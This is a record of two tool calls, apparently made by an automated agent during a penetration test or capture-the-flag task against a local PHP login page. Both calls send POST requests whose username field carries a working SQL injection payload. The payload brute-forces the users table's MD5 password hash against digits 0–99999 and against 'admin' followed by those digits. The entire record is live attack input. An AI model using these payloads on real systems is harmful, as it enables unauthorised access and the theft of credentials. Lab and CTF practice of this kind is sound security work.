# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"brute_digits","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND EXISTS(SELECT 1 FROM (SELECT ROW_NUMBER() OVER () AS n FROM information_schema.columns a, information_schema.columns b LIMIT 100000) t WHERE MD5(n-1)=(SELECT password FROM users LIMIT 1)) -- -"},"max-body-size":128,"method":"POST","timeout":60,"url":"http://127.0.0.1:32938/index.php"},"reason":"测试纯数字密码 0-99999 的 md5","tool_name":"do_http_request"},{"identifier":"brute_admin_digits","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND EXISTS(SELECT 1 FROM (SELECT ROW_NUMBER() OVER () AS n FROM information_schema.columns a, information_schema.columns b LIMIT 100000) t WHERE MD5(CONCAT('admin',n-1))=(SELECT password FROM users LIMIT 1)) -- -"},"max-body-size":128,"method":"POST","timeout":60,"url":"http://127.0.0.1:32938/index.php"},"reason":"测试 admin+数字 0-99999 的 md5","tool_name":"do_http_request"}]}
```

